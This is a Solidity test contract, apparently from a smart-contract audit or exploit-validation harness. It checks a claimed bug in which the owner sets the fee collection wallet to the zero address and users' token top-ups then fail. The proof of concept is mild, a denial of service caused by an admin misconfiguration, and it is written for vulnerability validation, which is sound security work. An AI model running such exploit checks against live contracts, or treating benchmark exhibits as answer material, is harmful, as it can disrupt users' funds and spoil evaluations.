// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9012_L02_r1 is ExhibitHarness {
    address internal constant USER = address(0xBEEF);

    function _setupPayments() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(USER, 1_000_000e18);
        vm.prank(USER);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        _attacker(USER);
        _protocol(address(blueprint));
        _setupPayments();

        // Claimed bug: owner can set fee wallet to zero.
        bool setOk;
        try blueprint.setFeeCollectionWalletAddress(address(0)) {
            setOk = true;
        } catch {
            setOk = false;
        }
        assertTrue(setOk, "zero fee wallet was rejected (no vulnerability)");

        // If zero wallet were accepted, top-ups must fail.
        vm.prank(USER);
        (bool dustOk,) = address(blueprint).call(
            abi.encodeWithSignature("userTopUp(address,uint256)", address(mockToken), 1)
        );
        assertFalse(dustOk, "dust top-up succeeded with zero fee wallet");

        vm.prank(USER);
        (bool largeOk,) = address(blueprint).call(
            abi.encodeWithSignature("userTopUp(address,uint256)", address(mockToken), 500_000e18)
        );
        assertFalse(largeOk, "large top-up succeeded with zero fee wallet");
    }
}
